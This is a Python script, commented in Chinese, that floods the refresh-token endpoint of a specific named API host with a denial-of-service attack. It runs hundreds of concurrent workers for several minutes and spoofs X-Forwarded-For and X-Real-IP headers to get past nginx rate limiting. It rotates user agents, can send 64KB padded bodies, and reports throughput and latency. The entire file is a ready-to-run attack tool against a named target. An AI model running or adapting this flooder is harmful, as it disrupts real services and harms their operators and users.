#!/usr/bin/env python3
"""
/api/v1/auth/refresh 高速小包洪泛 (不走 nginx limit_req, 实测 40 连随机 XFF 全 401 无 429)
每请求 ~55B JSON, 服务端 JSON 解析 + JWT/refresh 校验 + 401 响应 + 访问日志/WAF 开销。

用法:
  python dos_refresh.py --concurrency 400 --duration 560
"""
import argparse
import asyncio
import random
import string
import time
from collections import Counter

import aiohttp

UAS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15",
    "curl/8.5.0",
]
ALPH = string.ascii_lowercase + string.digits


def rand_ip():
    return "%d.%d.%d.%d" % (random.randint(11, 222), random.randint(0, 255), random.randint(0, 255), random.randint(1, 254))


class Stats:
    def __init__(self):
        self.status = Counter()
        self.err = Counter()
        self.sent = 0
        self.start = time.time()
        self.lat = []


async def worker(args, stats, session):
    while time.time() < args.end_ts:
        headers = {
            "Content-Type": "application/json",
            "X-Forwarded-For": rand_ip(),
            "X-Real-IP": rand_ip(),
            "User-Agent": random.choice(UAS),
        }
        if args.mode == "junk":
            body = '{"refresh_token":"rt_%s"}' % "".join(random.choice(ALPH) for _ in range(16))
        else:
            body = '{"refresh_token":"%s"}' % ("A" * (args.pad_kb * 1024))
        t0 = time.perf_counter()
        try:
            async with session.post(args.url, data=body, headers=headers,
                                    timeout=aiohttp.ClientTimeout(total=args.timeout, connect=4)) as r:
                await r.read()
                stats.status[r.status] += 1
        except Exception as e:
            stats.err[type(e).__name__] += 1
        stats.sent += 1
        stats.lat.append(time.perf_counter() - t0)


async def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--url", default="https://api.xjzznb.xyz/api/v1/auth/refresh")
    ap.add_argument("--concurrency", type=int, default=400)
    ap.add_argument("--duration", type=int, default=560)
    ap.add_argument("--timeout", type=float, default=15)
    ap.add_argument("--mode", default="junk", choices=["junk", "pad"])
    ap.add_argument("--pad-kb", type=int, default=64)
    args = ap.parse_args()

    print(f"target={args.url} conc={args.concurrency} dur={args.duration}s mode={args.mode}")
    stats = Stats()
    args.end_ts = time.time() + args.duration
    conn = aiohttp.TCPConnector(limit=max(1, args.concurrency), ssl=False, keepalive_timeout=60)
    async with aiohttp.ClientSession(connector=conn) as session:
        tasks = [asyncio.create_task(worker(args, stats, session)) for _ in range(args.concurrency)]
        while time.time() < args.end_ts:
            await asyncio.sleep(min(5.0, max(0.1, args.end_ts - time.time())))
            el = max(0.001, time.time() - stats.start)
            print(f"[{el:5.1f}s] sent={stats.sent} rps={stats.sent/el:.1f} status={dict(stats.status)} err={dict(stats.err)}", flush=True)
        for t in tasks:
            t.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
    el = max(0.001, time.time() - stats.start)
    lat = sorted(stats.lat)
    def pct(p):
        return lat[min(len(lat) - 1, int(len(lat) * p / 100))] * 1000 if lat else 0
    print(f"\n===== 结果 =====\n耗时 {el:.1f}s 请求 {stats.sent} 吞吐 {stats.sent/el:.1f} rps")
    print(f"status={dict(stats.status)} err={dict(stats.err)}")
    print(f"latency ms p50={pct(50):.0f} p95={pct(95):.0f} max={pct(100):.0f}")


if __name__ == "__main__":
    asyncio.run(main())
